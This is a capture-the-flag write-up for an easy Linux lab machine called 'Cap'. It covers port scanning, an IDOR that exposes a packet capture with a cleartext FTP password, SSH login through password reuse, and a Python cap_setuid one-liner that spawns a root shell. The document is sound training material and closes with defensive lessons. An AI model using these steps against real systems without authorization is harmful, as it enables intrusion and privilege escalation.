# Cap

![Cap](images/machine.jpg)

## Summary

| | |
|---|---|
| **OS** | Linux (Ubuntu) |
| **Difficulty** | Easy |
| **IP** | 10.129.141.114 |
| **Date** | 2026-12-02 |

A Gunicorn "Security Dashboard" lets any user capture and download network traffic as PCAP files, referenced by a sequential ID. Changing the ID (IDOR) exposes an older capture containing a cleartext FTP login for `nathan`, and the same password works over SSH. For root, `python3.8` has the `cap_setuid` capability, which allows spawning a root shell.

> **Attack path:** Web dashboard IDOR → PCAP with cleartext FTP creds → SSH as `nathan` (password reuse) → `cap_setuid` on `python3.8` → root

## Enumeration

Full TCP port scan, then service and script scan on the open ports:

```bash
nmap -sS --open -Pn -p- -T5 10.129.141.114
nmap -sVC --open -Pn -p 21,22,80 -T5 10.129.141.114
```

![nmap full port scan](images/nmapsS.jpg)
![nmap service scan](images/nmapsVC.jpg)

| Port | Service | Version |
|------|---------|---------|
| 21 | FTP | vsftpd 3.0.3 |
| 22 | SSH | OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 |
| 80 | HTTP | Gunicorn (Security Dashboard) |

### Web (port 80)

The site is a security dashboard, already logged in as **Nathan**, with no authentication required.

![Dashboard](images/web1.jpg)

The **Security Snapshot (5 Second PCAP + Analysis)** page captures 5 seconds of traffic and redirects to `/data/<id>`, where the capture can be downloaded.

![Security snapshot](images/web2.jpg)

My own capture landed on `/data/1`, and the downloaded `1.pcap` was empty (0 packets):

![1.pcap in Wireshark](images/wireshark1.jpg)

## Exploitation / Foothold

### IDOR on `/data/<id>`

The capture ID is a simple sequential number and is not tied to the user who created it. Browsing to `/data/0` returns a capture taken before mine, with 72 packets, which can be downloaded:

![Downloading 0.pcap via IDOR](images/web3.jpg)

### Cleartext credentials in the PCAP

Opening `0.pcap` in Wireshark and following the FTP TCP stream reveals a full login in cleartext:

![FTP credentials in 0.pcap](images/wireshark2.jpg)

```
USER nathan
PASS Buck3tH4TF0RM3!
230 Login successful.
```

### FTP and SSH

Anonymous FTP login is not allowed, but nathan's credentials work:

```bash
ftp 10.129.141.114
```

![Anonymous FTP denied](images/ftp1.jpg)
![FTP as nathan](images/ftp2.jpg)

The password is reused for SSH, which gives a proper shell:

```bash
ssh nathan@10.129.141.114
```

![SSH as nathan](images/ssh1.jpg)

```bash
cat /home/nathan/user.txt
```

![User flag](images/user-evidence.jpg)

## Privilege Escalation

Basic local enumeration: identity, SUID binaries and file capabilities.

```bash
id ; whoami ; hostname ; uname -a
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
```

![Privesc enumeration](images/mapping_privesc.jpg)

The SUID list has nothing unusual, but `getcap` shows:

```
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

`cap_setuid` lets the Python process change its UID to 0. Using the [GTFOBins python capabilities](https://gtfobins.github.io/gtfobins/python/#capabilities) technique:

```bash
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.execl("/bin/bash", "bash")'
```

![Root shell via cap_setuid](images/priv_esc-root.jpg)

```bash
cat /root/root.txt
```

![Root flag](images/root-evidence.jpg)

## Flags

| Flag | Location |
|------|----------|
| User | `/home/nathan/user.txt` |
| Root | `/root/root.txt` |

> Flag values are not published.

## Conclusion & Lessons Learned

- **IDOR:** resources addressed by predictable IDs must be checked against the requesting user. Always try `0`, `1` and neighboring IDs.
- **Cleartext protocols:** FTP sends credentials in the clear, so any captured traffic can leak them. Use SFTP/FTPS.
- **Password reuse:** the FTP password also worked for SSH.
- **Linux capabilities:** `getcap -r /` belongs in every privesc checklist. `cap_setuid` on an interpreter is equivalent to root.
